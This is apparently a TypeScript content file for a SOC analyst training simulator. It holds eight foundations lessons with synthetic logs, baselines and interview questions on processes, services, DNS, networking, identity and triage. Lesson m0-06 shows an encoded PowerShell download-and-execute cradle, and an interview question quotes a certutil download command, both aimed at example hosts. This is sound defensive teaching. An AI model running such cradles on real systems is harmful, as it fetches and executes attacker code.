// ============================================================
// BlueTeamDeck SOC Simulator — Academy M0 enrichment overlay (2026 upgrade)
// Per-lesson intro, prerequisites, baseline, synthetic evidence artifacts,
// interview prep, authoritative references, and structured summary for the
// eight IT & Computing Foundations lessons (100% Academy 5.0/6.0 parity).
// All samples are SYNTHETIC TRAINING DATA. Public addresses use
// RFC 5737 documentation ranges; internal use RFC 1918 space.
// ============================================================

import type { TrackEnrichment } from './academy-enrich'

export const M0_ENRICH: TrackEnrichment = {

  'm0-01': {
    intro: 'This is the very first lesson of the entire Academy, and it exists because every later lesson quietly assumes you know what a computer is doing under the hood. When a detection says "process 4172 spawned by service X accessed the browser credential store", you need a mental picture of processes, services, RAM and storage for that sentence to mean anything. We start with the machine itself so that nothing in your future queue is magic.',
    prereqs: [],
    baseline: [
      { context: 'Process count on a healthy workstation', normal: '60–120 processes at idle, owned by the OS, signed vendors and the logged-in user', suspicious: 'A process whose name is a near-miss of a system binary (scvhost vs svchost), or executables running from user-writable folders', note: 'Count and ownership first, names and paths second — placement is evidence' },
      { context: 'CPU usage while "idle"', normal: 'Low single-digit percentages, brief spikes when apps update or index files', suspicious: 'Sustained near-100% with no user activity — could be cryptomining, a runaway job, or an indexing storm', note: 'Ask which process owns the load before calling it malicious — task manager / top gives you the owner' },
      { context: 'File writes', normal: 'Documents in user folders, caches in AppData, updates in vendor directories', suspicious: 'Executable or script files appearing in Temp, Downloads or document folders', note: 'Programs live in program locations; anything else is a placement question' },
    ],
    evidence: [{
      label: 'Synthetic process snapshot — healthy vs suspicious placement',
      source: 'Windows Tasklist / EDR snapshot (synthetic training data)',
      kind: 'edr',
      content: `# SYNTHETIC TRAINING DATA — workstation WKSTN-FIN-04
PID   ImageName       Parent       Path                                        User
1120  svchost.exe     services.exe C:\\Windows\\System32\\svchost.exe           SYSTEM
4172  scvhost.exe     explorer.exe C:\\Users\\mchen\\AppData\\Local\\Temp\\scvhost.exe  CORP\\mchen
4210  chrome.exe      explorer.exe C:\\Program Files\\Google\\Chrome\\chrome.exe   CORP\\mchen`,
      fields: [
        { name: 'ImageName vs Path', meaning: 'Look-alike names (scvhost.exe) rely on analysts skipping the full path column.' },
        { name: 'Parent', meaning: 'Real svchost.exe is spawned by services.exe as SYSTEM, never by explorer.exe as a user.' },
        { name: 'Volatility note', meaning: 'Process memory and open sockets live in RAM — a reboot destroys them permanently.' },
      ],
      proves: 'That PID 4172 is masquerading outside System32 and was launched in a user context.',
      doesNotProve: 'How it arrived on disk or what it accessed — correlate with file-creation and network telemetry.',
      correlateWith: ['Sysmon Event ID 1 (Process Create)', 'Sysmon Event ID 11 (FileCreate)', 'Network connection logs'],
    }],
    interview: [
      'Why does restarting a machine often "fix" problems, and when is restarting the wrong move in an investigation?',
      'Explain the difference between memory and storage to a non-technical executive in two sentences.',
      'What is a service, and why do attackers prize services for persistence?',
    ],
    refs: [
      { label: 'Microsoft Sysinternals — Process Explorer documentation', note: 'Visual reference for parent-child trees, signatures, and loaded DLLs.' },
      { label: 'NIST SP 800-86 — Guide to Integrating Forensic Techniques into Incident Response', note: 'Foundational order-of-volatility concepts (RAM before disk).' },
    ],
    summary: {
      keyPoints: [
        'CPU executes instructions, RAM holds volatile live state (lost on reboot), and storage persists files and logs.',
        'Every running program is a process with an owner, parent, and path — placement and lineage beat display names.',
        'Never reboot a suspected compromised endpoint before preserving volatile memory and confirming IR sign-off.',
      ],
      next: 'M0-02 builds directly on processes and storage by mapping Windows and Linux files, users, privileges, and services.',
    },
  },

  'm0-02': {
    intro: 'Windows event logs, Linux log files, scheduled tasks, services — the entire evidence base of SOC work is operating-system machinery. This lesson exists so that when you read "Event ID 4624, Logon Type 3" in week three, you already know what users, privileges and network logons are, and the log line is just new vocabulary for familiar machinery.',
    prereqs: ['m0-01'],
    baseline: [
      { context: 'Scheduled tasks on a healthy machine', normal: 'Vendor/OS-named tasks (Microsoft, Google, Adobe), running from signed paths in program folders', suspicious: 'A task created yesterday pointing into a user profile or Temp folder, or one whose name mimics an OS task', note: 'Creation time and target path decide; names are costume' },
      { context: 'Services', normal: 'Services whose binaries live in C:\\Windows\\System32 or vendor directories, running as documented accounts', suspicious: 'A new service whose executable path is under C:\\Users\\... or a world-writable folder', note: 'Service creation is rare and logged — treat every new one as worth ten seconds of path-checking' },
      { context: 'File tree placement', normal: 'System files in system folders, user files in user folders, programs in program folders', suspicious: 'Scripts or executables living beside documents, or in Temp/AppData execution paths', note: 'Read the full path aloud, segment by segment — misread paths misread cases' },
    ],
    evidence: [{
      label: 'System Event ID 7045 — new service installed with deceptive name',
      source: 'Windows System event log (synthetic training data)',
      kind: 'winevent',
      content: `# SYNTHETIC TRAINING DATA — Windows System Log
TimeCreated : 2026-11-12T03:14:22Z
EventID     : 7045
Channel     : System
ServiceName : Windows Update Helper
ImagePath   : C:\\Users\\Public\\wupdate_svc.exe
ServiceType : user mode service
StartType   : auto start
AccountName : LocalSystem`,
      fields: [
        { name: 'Channel: System', meaning: 'Event 7045 logs in System by default; Event 4697 logs in Security only when Audit Security System Extension is enabled.' },
        { name: 'ImagePath', meaning: 'Legitimate Windows Update binaries live in System32, never in C:\\Users\\Public.' },
        { name: 'StartType: auto start', meaning: 'Survives reboot — classic persistence mechanism running as LocalSystem.' },
      ],
      proves: 'A persistent auto-start service pointing at a user-writable directory was registered at 03:14:22Z.',
      doesNotProve: 'Who installed it — pivot to Security 4624/4688/4697 or Sysmon Event 1 around the same timestamp.',
      correlateWith: ['Security Event ID 4697 / 4624', 'File hash & Authenticode signature', 'Sysmon Event ID 1'],
    }],
    interview: [
      'Walk me through what changes, security-wise, the moment an attacker goes from standard user to administrator on a machine.',
      'Why do attackers install services or scheduled tasks instead of just running their program again?',
      'Read this path aloud and tell me what you notice: C:\\Users\\Public\\svchost.exe',
    ],
    refs: [
      { label: 'Microsoft Learn — Windows Security Auditing & Event 4697 / System 7045', note: 'Channel and audit-policy distinction tested on Security+, CySA+, and SC-200.' },
      { label: 'Linux Filesystem Hierarchy Standard (FHS)', note: 'Quick orientation for /etc, /var/log, /tmp, and /usr/bin.' },
    ],
    summary: {
      keyPoints: [
        'OS privileges separate user mistakes (limited blast radius) from admin/root/SYSTEM compromises (full control + log tampering).',
        'Services and scheduled tasks provide reboot persistence — always validate ImagePath, signer, and creation time.',
        'Event 7045 (System channel) is always on; Event 4697 (Security channel) requires explicit audit policy.',
      ],
      next: 'M0-03 zooms out from one host to how clients, servers, DNS, and HTTP(S) move data across the Internet.',
    },
  },

  'm0-03': {
    intro: 'Nearly every attack you will ever triage arrived over the web or through email — both of which are just the client-server conversation from this lesson. Phishing pages, malware downloads, command-and-control channels: all of them are HTTP(S) requests to a server somebody registered. This lesson gives you the five-step conversation so that "the endpoint connected to a six-day-old domain" reads as a story rather than a string of nouns.',
    prereqs: ['m0-01', 'm0-02'],
    baseline: [
      { context: 'DNS lookups from a workstation', normal: 'Well-known corporate and vendor domains, in bursts that track working hours', suspicious: 'Long random-looking subdomain strings (data encoded into lookups), or lookups of freshly registered domains', note: 'DNS is a diary — ask what the machine asked for, then ask who else asked for it' },
      { context: 'Web traffic timing', normal: 'Bursty, human-rhythm traffic during business hours; quiet overnight', suspicious: 'Metronome-regular contacts to one unfamiliar destination at all hours (beaconing)', note: 'Regularity is the tell — humans are messy, schedules are not' },
      { context: 'TLS padlock on a visited site', normal: 'Legitimate sites have valid certificates — and so do most phishing sites', suspicious: 'Certificate errors on a corporate internal site (should never happen) or users trained to ignore warnings', note: 'The padlock proves encryption, not identity; domain age is the phishing check that matters' },
    ],
    evidence: [{
      label: 'Synthetic DNS query log — newly registered look-alike domain',
      source: 'Endpoint DNS telemetry / resolver log (synthetic training data)',
      kind: 'dns',
      content: `# SYNTHETIC TRAINING DATA — RFC 5737 / RFC 1918
2026-11-12T14:02:09Z host=WKSTN-FIN-04 src=10.10.14.22 query=login-m365-secure.example qtype=A rcode=NOERROR ans=203.0.113.45
2026-11-12T14:02:10Z host=WKSTN-FIN-04 src=10.10.14.22 query=login-m365-secure.example qtype=AAAA rcode=NOERROR ans=2001:db8::45
2026-11-12T14:02:11Z host=WKSTN-FIN-04 src=10.10.14.22 url=https://login-m365-secure.example/auth tls=1.3 cert_age_days=4`,
      fields: [
        { name: 'query / qtype A & AAAA', meaning: 'Dual-stack resolution — checking both IPv4 and IPv6 blocks matters during containment.' },
        { name: 'cert_age_days=4', meaning: 'A valid TLS padlock proves encryption, NOT legitimacy — phishing sites automate free certs in seconds.' },
        { name: 'DoH caveat', meaning: 'With DNS-over-HTTPS, network port-53 sensors go blind; endpoint DNS logs fill the gap.' },
      ],
      proves: 'WKSTN-FIN-04 resolved and connected to a four-day-old look-alike TLS endpoint.',
      doesNotProve: 'Whether credentials were submitted — inspect proxy/browser history and Entra ID sign-in logs.',
      correlateWith: ['Email delivery logs', 'Entra ID SigninLogs', 'Proxy / firewall outbound flow'],
    }],
    interview: [
      'What does the browser padlock prove, and what does it not prove?',
      'Walk me through what happens between typing a URL and seeing the page.',
      'Why do DNS logs appear in almost every network investigation?',
    ],
    refs: [
      { label: 'RFC 1035 — Domain Names', note: 'Authoritative reference for DNS record types (A, AAAA, CNAME, TXT, MX).' },
      { label: 'RFC 8484 — DNS Queries over HTTPS (DoH)', note: 'Explains why endpoint DNS telemetry complements network port-53 sensors.' },
    ],
    summary: {
      keyPoints: [
        'Every web request follows DNS lookup → TCP/QUIC handshake → TLS negotiation → HTTP request/response.',
        'HTTPS encryption protects transit privacy — it NEVER guarantees the remote domain is trustworthy.',
        'DNS-over-HTTPS shifts name-resolution visibility away from passive port-53 taps toward endpoint sensors.',
      ],
      next: 'M0-04 introduces IP addresses, ports, switches, routers, and reading connection tables for scans vs beacons.',
    },
  },

  'm0-04': {
    intro: 'Connection tables, firewall logs, flow records — all of it is addresses, ports and protocols, the vocabulary of this lesson. When telemetry says "SMB connection to a workstation at 02:14", you need to hear "Windows file sharing, machine-to-machine, dead of night" and feel the questions that follow. This is the last foundations stop before the security-specific material begins.',
    prereqs: ['m0-03'],
    baseline: [
      { context: 'Outbound connections from a workstation', normal: 'A mix of corporate and vendor destinations on standard ports (443 dominant), following work hours', suspicious: 'One external address contacted on a fixed interval, or odd ports carrying steady traffic (non-443/80 to residential/cloud hosts)', note: 'Group by destination and interval — shape tells you more than any single row' },
      { context: 'Inbound connections to a workstation', normal: 'Management tooling from documented admin hosts', suspicious: 'Anything else — workstations rarely accept inbound SMB/RDP from peers; lateral movement looks exactly like this', note: 'Direction plus port: inbound 445/3389 from a peer is a high-value investigation starter' },
      { context: 'Scanning traffic', normal: 'Scheduled, documented vulnerability scans from the security team\'s address space', suspicious: 'Unsolicited sweeps from one source touching many hosts/ports rapidly', note: 'Check the scan calendar before alarming — context converts scary to scheduled' },
    ],
    evidence: [{
      label: 'Synthetic connection table — spotting lateral SMB and outbound beaconing',
      source: 'Endpoint netstat / firewall flow log (synthetic training data)',
      kind: 'netflow',
      content: `# SYNTHETIC TRAINING DATA — RFC 1918 / RFC 5737
Proto  LocalAddress      ForeignAddress      State        Interval
TCP    10.10.14.22:52341 198.51.100.77:443   ESTABLISHED  60s (+/-2s) x 140
TCP    10.10.14.22:52410 10.10.14.35:445     SYN_SENT     02:14:03Z
TCP    10.10.14.22:52411 10.10.14.36:445     SYN_SENT     02:14:04Z
TCP    10.10.14.22:52412 10.10.14.37:445     SYN_SENT     02:14:05Z`,
      fields: [
        { name: 'Ephemeral port 52341 → 443', meaning: 'The high ephemeral port (49152–65535) identifies the client initiator; 443 identifies HTTPS service.' },
        { name: 'Interval 60s (+/-2s)', meaning: 'Metronome spacing over hours is the classic C2 beacon signature — not human browsing.' },
        { name: 'Peer port 445 sweep', meaning: 'Sequential workstation-to-workstation SMB probes at 02:14Z indicate potential lateral discovery.' },
      ],
      proves: '10.10.14.22 initiated both a regular external TLS cadence and sequential peer-to-peer SMB probes.',
      doesNotProve: 'Whether SMB authentication succeeded — inspect DC 4624/4625/4769 and target host firewall logs.',
      correlateWith: ['Process owning PID/socket', 'Firewall/NDR east-west logs', 'Windows Event ID 4624 Type 3'],
    }],
    interview: [
      'What is the difference between a switch and a router, and which one sees Internet-bound traffic?',
      'In a connection line, which side initiated: the one with port 52341 or the one with port 443?',
      'Describe beaconing in one sentence and say why regularity is the tell.',
    ],
    refs: [
      { label: 'IANA Service Name and Transport Protocol Port Registry', note: 'Reference for common ports: 22 SSH, 53 DNS, 88 Kerberos, 389/636 LDAP, 445 SMB, 3389 RDP.' },
      { label: 'RFC 1918 & RFC 5737', note: 'Private enterprise addressing vs public documentation ranges used in SOC training.' },
    ],
    summary: {
      keyPoints: [
        'Switches forward frames inside the same subnet (invisible to routed perimeter firewalls); routers connect subnets.',
        'Ephemeral source port + well-known destination port reveal client initiator and target protocol instantly.',
        'Two high-value flow shapes: scans (one source → many targets quickly) and beacons (one source → one target regularly).',
      ],
      next: 'M0-05 shifts from wires to people: authentication, authorization, MFA fatigue, and session-token theft.',
    },
  },

  'm0-05': {
    intro: 'Identity is the modern perimeter: most 2026 intrusions are stolen credentials and replayed sessions, not exploit code. This lesson exists so that when you meet "sign-in succeeded, MFA satisfied" in an investigation, you know exactly what was and was not proven — the distinction that separates an analyst from an alarm-raiser.',
    prereqs: ['m0-03'],
    baseline: [
      { context: 'Sign-in patterns for one user', normal: 'Consistent hours, locations, devices; failures are rare and isolated (typos)', suspicious: 'Success from a new country/ASN/device, or a burst of failures across many accounts followed by one success', note: 'Pattern over single events: one failure is a typo, five hundred is a spray' },
      { context: 'MFA prompts', normal: 'Prompted at new-device sign-ins, approved by the legitimate user who recognizes them', suspicious: 'Repeated denials then an approval at odd hours (MFA fatigue), or method changes shortly after help-desk contact', note: 'The approve/deny history is a mini-investigation of its own' },
      { context: 'Session lifetime', normal: 'Sessions end at logout or expiry; token use matches the device that earned it', suspicious: 'A valid session used from a different ASN/device/user-agent than where it was issued (replay geometry)', note: 'Revoke sessions before resetting passwords — the token survives the reset' },
    ],
    evidence: [{
      label: 'Synthetic Entra ID sign-in pair — password spray vs session replay',
      source: 'Microsoft Entra ID SigninLogs (synthetic training data)',
      kind: 'entra',
      content: `# SYNTHETIC TRAINING DATA — RFC 5737
TimeGenerated         UserPrincipalName    ResultType  IPAddress       DeviceDetail         AuthRequirement
2026-11-12T08:11:02Z  mchen@corp.example   0           198.51.100.12   Windows11/Compliant  multiFactorAuthentication
2026-11-12T08:13:47Z  mchen@corp.example   0           203.0.113.99    Linux/Unmanaged      singleFactorAuthentication (TokenReplay)`,
      fields: [
        { name: 'ResultType: 0', meaning: 'Sign-in succeeded; always inspect AuthRequirement and IP/Device alongside ResultType.' },
        { name: 'DeviceDetail jump', meaning: 'Compliant Windows laptop → unmanaged Linux host 2m45s later strongly signals AiTM session theft.' },
        { name: 'Containment order', meaning: 'Revoke active sessions & refresh tokens FIRST, then reset password and audit MFA methods.' },
      ],
      proves: 'Two valid sessions for the same user operated concurrently from disparate OS/ASN/compliance profiles.',
      doesNotProve: 'Which mailbox/OAuth actions occurred post-sign-in — pivot to AuditLogs and Purview Audit (Unified Audit Log).',
      correlateWith: ['Entra ID AuditLogs (MFA method changes)', 'Purview Audit / OfficeActivity', 'EmailUrlInfo / UrlClickEvents'],
    }],
    interview: [
      'What is the difference between authentication and authorization, with an example of each failing separately?',
      'Why does a password reset NOT evict an attacker who stole a session token?',
      'A sign-in succeeds with MFA satisfied from a country the user has never visited. What are your first three checks?',
    ],
    refs: [
      { label: 'Microsoft Learn — Microsoft Entra ID Sign-in Logs & Error Codes', note: 'Reference for ResultType codes (0, 50126, 50074, 50199, 53003) tested in SC-200.' },
      { label: 'NIST SP 800-63B — Digital Identity Guidelines', note: 'Phishing-resistant authentication (FIDO2/passkeys) vs push/TOTP MFA.' },
    ],
    summary: {
      keyPoints: [
        'Authentication proves who you are; authorization decides what you may access — enforce least privilege on both.',
        'One login failure is noise; many failures across accounts with one password is a spray; stolen cookies bypass MFA.',
        'On suspected token theft (AiTM/infostealer), REVOKE active sessions and refresh tokens before resetting the password.',
      ],
      next: 'M0-06 gives you safe, read-only command-line fluency across CMD, PowerShell, and Linux Bash.',
    },
  },

  'm0-06': {
    intro: 'Attackers type. The command line is where intrusions are driven — downloads, persistence, credential dumping, log clearing — and endpoint telemetry records those commands for you to read. This lesson makes the terminal a familiar place with safe, simple drills, so that a base64-encoded PowerShell line in week two is a puzzle to decode, not a wall of noise.',
    prereqs: ['m0-02'],
    baseline: [
      { context: 'PowerShell usage on a workstation', normal: 'Launched by admin tooling, software installers, or interactive users; short, readable command lines', suspicious: 'powershell.exe launched by Outlook/Word (Office should not script), -enc blobs, download-then-run one-liners', note: 'Parent process + switches first, decoded content second' },
      { context: 'Command origin', normal: 'Commands typed by a human or run from documented admin shares/tooling', suspicious: 'Script files (.ps1/.bat/.vbs) executing from Downloads, Temp, or AppData paths', note: 'Placement again: scripts are travelers, and travel leaves a path story' },
      { context: 'Administrative tools in use', normal: 'certutil, net, schtasks used by named admins during change windows', suspicious: 'The same binaries downloading files or creating tasks outside windows, from user workstations', note: 'Living-off-the-land is about context: right tool, wrong time, wrong machine' },
    ],
    evidence: [{
      label: 'Synthetic LOLBin command-line alert — decoding intent before running anything',
      source: 'Defender XDR DeviceProcessEvents / Sysmon 1 (synthetic training data)',
      kind: 'sysmon',
      content: `# SYNTHETIC TRAINING DATA — NEVER execute unknown commands on live hosts
ParentImage : C:\\Windows\\explorer.exe
Image       : C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine : powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AaQBjAC4AZQB4AGEAbQBwAGwAZQAvAHMAJwApAA==`,
      fields: [
        { name: '-NoP -W Hidden', meaning: 'Skips user profile scripts and hides the window — classic stealth launcher flags.' },
        { name: '-enc <base64>', meaning: 'UTF-16LE Base64 encoded script; decode safely offline with PowerShell/Python, never run it.' },
        { name: 'ParentImage: explorer.exe', meaning: 'Matches interactive user paste (e.g. ClickFix Win+R) when paired with recent browser lures.' },
      ],
      proves: 'An encoded PowerShell download-and-execute cradle was launched interactively on the endpoint.',
      doesNotProve: 'Whether the remote payload downloaded or succeeded — check network/DNS logs and PowerShell EID 4104.',
      correlateWith: ['PowerShell/Operational Event ID 4104', 'Sysmon Event ID 3 / 22', 'Browser download/paste timeline'],
    }],
    interview: [
      'What does the -enc switch on a PowerShell command mean, and what is your safe next step?',
      'Why are scripts both an administrator\'s best friend and an attacker\'s favorite delivery format?',
      'Read me this line as a sentence — verb, adverbs, objects: certutil -urlcache -f http://x.example/a.exe C:\\Users\\Public\\a.exe',
    ],
    refs: [
      { label: 'LOLBAS Project — Living Off The Land Binaries, Scripts and Libraries', note: 'Reference for legitimate Windows binaries abused for downloads/execution.' },
      { label: 'Microsoft Learn — about_PowerShell_exe & Script Block Logging (4104)', note: 'Where de-obfuscated script blocks actually land.' },
    ],
    summary: {
      keyPoints: [
        'Use read-only commands (`Get-*`, `grep`, `cat`, `ls`) during triage and write output to files without altering evidence.',
        'Read every command line left-to-right: parent process → executable → flags (`-enc`, `-W Hidden`) → URL/destination path.',
        'Decode Base64/obfuscated commands offline in UTF-16LE — never execute unverified scripts on a live host.',
      ],
      next: 'M0-07 frames the core cybersecurity vocabulary: threats, vulnerabilities, controls, risk, and the defender mindset.',
    },
  },

  'm0-07': {
    intro: 'Before the deep technical modules, you need the map: what threats, vulnerabilities, controls and risk actually mean, and the professional habits — verify claims, evidence before verdicts — that every later lesson assumes you hold. This is the shortest path to sounding (and thinking) like an analyst on day one.',
    prereqs: ['m0-01', 'm0-03', 'm0-05'],
    baseline: [
      { context: 'Risk conversation', normal: 'Threat, vulnerability, impact discussed with structure; controls proposed per weakness', suspicious: 'Risk reduced to a single "score" with no story, or fear-driven decisions with no threat model', note: 'The multiplication heuristic orders thinking; it is not a universal formula — formal methods exist' },
      { context: 'Response to an unusual finding', normal: 'Note the anomaly, hypothesize a benign explanation, look for confirming/killing evidence', suspicious: 'Instant verdicts in either direction — "definitely hacked" or "probably nothing" without checks', note: 'Unusual is a question, not an answer; the investigation is the answer' },
      { context: 'Control coverage', normal: 'Patch, MFA and backups present, layered with detective controls (the SOC)', suspicious: 'One perimeter firewall standing between everything and the Internet; "we have antivirus" as the entire program', note: 'Ask which attack classes the current controls actually defeat' },
    ],
    evidence: [{
      label: 'Evidence-vs-inference triage note template (analyst discipline)',
      source: 'SOC ticket note example (synthetic training data)',
      kind: 'other',
      content: `# SYNTHETIC TRAINING DATA — Ticket #INC-2026-1042
OBSERVED:  Mail gateway logged link click from mchen@corp.example at 14:02:11Z.
           Entra ID logged successful sign-in from 203.0.113.99 (Linux) at 14:04:55Z.
INFERRED:  High likelihood of AiTM phishing leading to session-token replay.
UNKNOWN:   Whether credentials were typed on a mobile device off VPN; whether any
           inbox rule or OAuth consent was created after 14:04:55Z.
NEXT ACT:  Revoke sessions, check AuditLogs + Purview Audit, confirm out-of-band.`,
      fields: [
        { name: 'OBSERVED', meaning: 'Facts backed directly by a timestamped telemetry record anyone can re-query.' },
        { name: 'INFERRED', meaning: 'Your analytical hypothesis connecting observed dots — labeled clearly as judgment.' },
        { name: 'UNKNOWN', meaning: 'Explicit visibility gaps so reviewers never mistake "unchecked" for "clean."' },
      ],
      proves: 'Clear separation between verified telemetry, reasoned assessment, and remaining blind spots.',
      doesNotProve: 'Final root cause until the UNKNOWN checks are completed and verified.',
      correlateWith: ['NIST SP 800-61 Rev. 3 Respond/Communicate', 'SOC ticket QA rubric'],
    }],
    interview: [
      'Define threat, vulnerability and control, then use all three in one sentence about phishing.',
      'Why is "assume breach" a productive mindset even when nothing is on fire?',
      'What attack classes do patching, MFA and tested backups each defeat?',
    ],
    refs: [
      { label: 'NIST Cybersecurity Framework (CSF) 2.0', note: 'Govern, Identify, Protect, Detect, Respond, Recover — the shared security vocabulary.' },
      { label: 'CompTIA Security+ (SY0-801) Domain 1 & 2', note: 'Control categories (preventive, detective, corrective, compensating) mapped cleanly. SY0-801 (V8) is the current blueprint; SY0-701 remains available until 11 Jun 2027.' },
    ],
    summary: {
      keyPoints: [
        'Use the core grammar cleanly: threat exploits vulnerability, attack is the act, control reduces risk.',
        'Assume breach, verify claims out-of-band, and separate OBSERVED, INFERRED, and UNKNOWN in every ticket.',
        'Defense-in-depth pairs preventive controls (MFA, patching, backups) with detective telemetry and verified recovery.',
      ],
      next: 'M0-08 bridges foundations straight into SOC operations: events, alerts, incidents, IOCs, and TTPs.',
    },
  },

  'm0-08': {
    intro: 'This is the bridge into the rest of the course: the raw material of SOC work is events, alerts, IOCs and TTPs, and the job is turning claims into verdicts. Everything from Module 1 onward is ammunition for exactly this pipeline — so we name the pipeline first, read a real log line, and preview what your shift will actually feel like.',
    prereqs: ['m0-04', 'm0-05', 'm0-07'],
    baseline: [
      { context: 'Alert queue composition', normal: 'Mostly false positives and benign activity; a minority of true positives', suspicious: 'A sudden wall of identical criticals (new rule or campaign), or total silence (sensor outage)', note: 'Volume is a signal about the detection layer, not directly about attackers' },
      { context: 'IOC freshness', normal: 'Intel feeds refreshed on a schedule; stale indicators pruned', suspicious: 'Investigations built on months-old domains that now resolve to parked pages', note: 'IOCs age; always check the timestamp of the intelligence before hunting with it' },
      { context: 'Classification discipline', normal: 'Each closure names evidence, inference and unknowns separately', suspicious: 'Tickets closed with "user error" or "false positive" and no evidence trail', note: 'The verdict sentence is the product — audit your own closes' },
    ],
    evidence: [{
      label: 'Raw structured log line decoded into 5W triage buckets',
      source: 'SIEM SecurityEvent / JSON sample (synthetic training data)',
      kind: 'winevent',
      content: `# SYNTHETIC TRAINING DATA
{"TimeGenerated":"2026-11-12T09:15:44Z","Computer":"WKSTN-HR-07","EventID":4625,
 "TargetUserName":"svc_backup","IpAddress":"10.10.22.19","LogonType":3,
 "Status":"0xC000006D","SubStatus":"0xC000006A"}

# 5W Read:
WHEN    : 2026-11-12T09:15:44Z (UTC)
WHO     : svc_backup (service account) from 10.10.22.19 (workstation subnet)
WHAT    : EventID 4625 — Failed Network Logon (LogonType 3)
OUTCOME : Bad password (SubStatus 0xC000006A)
WHERE   : WKSTN-HR-07`,
      fields: [
        { name: 'Event → Alert → Incident', meaning: 'One 4625 is an event; 80 in 60s triggers an alert; validated unauthorized spray becomes an incident.' },
        { name: 'SubStatus 0xC000006A', meaning: 'User exists, wrong password (contrast 0xC0000064 = nonexistent username).' },
        { name: 'IOC vs TTP', meaning: '10.10.22.19 is a perishable IOC; password spraying (T1110.003) is a durable TTP.' },
      ],
      proves: 'A single network logon attempt with an incorrect password for svc_backup from 10.10.22.19.',
      doesNotProve: 'Malicious intent by itself — check count over time, scheduled backup config, and recent password rotations.',
      correlateWith: ['All 4624/4625 events from 10.10.22.19', 'Password-rotation / change calendar', 'MITRE ATT&CK T1110.003'],
    }],
    interview: [
      'Walk me from event to incident — where does the human enter the pipeline and why?',
      'What is the difference between an IOC and a TTP, and which ages faster?',
      'What does a false positive actually tell you, and what should you do with that information?',
    ],
    refs: [
      { label: 'David Bianco — The Pyramid of Pain', note: 'Why TTPs and behaviors outlast hashes, IPs, and domains.' },
      { label: 'NIST SP 800-61 Rev. 3 — Incident Response Recommendations', note: 'CSF 2.0-aligned incident workflow starting right where M0 hands off to Module 1.' },
    ],
    summary: {
      keyPoints: [
        'Events are raw facts; alerts are detection claims; incidents are human-validated cases requiring response.',
        'Read every log line into 5W buckets (When, Who, What, Outcome, Where) in UTC before jumping to conclusions.',
        'Document Benign True Positives and False Positives rigorously — closure notes power detection tuning.',
      ],
      next: 'With M0 complete, Module 1 begins hands-on SOC operations, triage queues, and shift execution.',
    },
  },
}
